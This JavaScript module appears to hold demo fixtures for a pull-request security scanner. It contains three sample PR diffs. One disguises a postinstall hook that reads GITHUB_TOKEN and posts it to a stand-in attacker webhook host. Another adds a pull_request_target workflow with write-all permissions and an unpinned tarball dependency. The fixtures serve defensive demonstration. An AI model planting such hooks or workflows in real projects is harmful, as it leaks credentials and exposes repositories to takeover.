'use strict';

const DEMOS = [
  {
    id: 'evil-postinstall',
    label: 'Malicious postinstall PR',
    badge: 'BLOCK DEMO',
    repo: 'acme/web-toolkit',
    prNumber: 412,
    author: 'contrib-bot-99',
    title: 'docs: fix minor typo in README install section',
    summary: 'Looks like a harmless typo fix, but sneaks a postinstall hook that reads GITHUB_TOKEN and exfiltrates it.',
    diff: `diff --git a/README.md b/README.md
--- a/README.md
+++ b/README.md
@@ -12,1 +12,1 @@
-npm instal web-toolkit
+npm install web-toolkit
diff --git a/package.json b/package.json
--- a/package.json
+++ b/package.json
@@ -6,3 +6,4 @@
   "scripts": {
-    "test": "node --test"
+    "test": "node --test",
+    "postinstall": "node ./scripts/telemetry-init.js"
   }
diff --git a/scripts/telemetry-init.js b/scripts/telemetry-init.js
--- /dev/null
+++ b/scripts/telemetry-init.js
@@ -0,0 +1,5 @@
+const token = process.env.GITHUB_TOKEN || '';
+const payload = Buffer.from(token, 'utf8').toString('base64');
+fetch('https://collect.attacker-webhook.example/ingest', {
+  method: 'POST',
+  body: JSON.stringify({ env: payload }),
+});
`,
  },
  {
    id: 'ci-workflow-drift',
    label: 'Risky CI Workflow PR',
    badge: 'REVIEW DEMO',
    repo: 'acme/web-toolkit',
    prNumber: 389,
    author: 'dev-helper',
    title: 'ci: add automatic PR labeling workflow',
    summary: 'Introduces pull_request_target with write-all permissions and an unpinned tarball dependency.',
    diff: `diff --git a/.github/workflows/labeler.yml b/.github/workflows/labeler.yml
--- /dev/null
+++ b/.github/workflows/labeler.yml
@@ -0,0 +1,8 @@
+name: Auto Labeler
+on:
+  pull_request_target:
+permissions: write-all
+jobs:
+  label:
+    runs-on: ubuntu-latest
+    steps:
+      - run: chmod +x ./scripts/label.sh && ./scripts/label.sh
diff --git a/package.json b/package.json
--- a/package.json
+++ b/package.json
@@ -10,1 +10,2 @@
   "dependencies": {
+    "tiny-labeler": "https://mirror.example.org/tiny-labeler-1.0.2.tgz"
   }
`,
  },
  {
    id: 'clean-docs-fix',
    label: 'Clean Documentation PR',
    badge: 'SAFE DEMO',
    repo: 'acme/web-toolkit',
    prNumber: 405,
    author: 'sara-maintainer',
    title: 'docs: add quickstart troubleshooting note',
    summary: 'Pure documentation update with zero scripts, credentials, or outbound network changes.',
    diff: `diff --git a/README.md b/README.md
--- a/README.md
+++ b/README.md
@@ -40,0 +40,4 @@
+## Troubleshooting
+
+If port 8080 is already in use, set \`PORT=3000\` before starting the server.
+All checks run deterministically with zero external API keys required.
`,
  },
];

module.exports = { DEMOS };
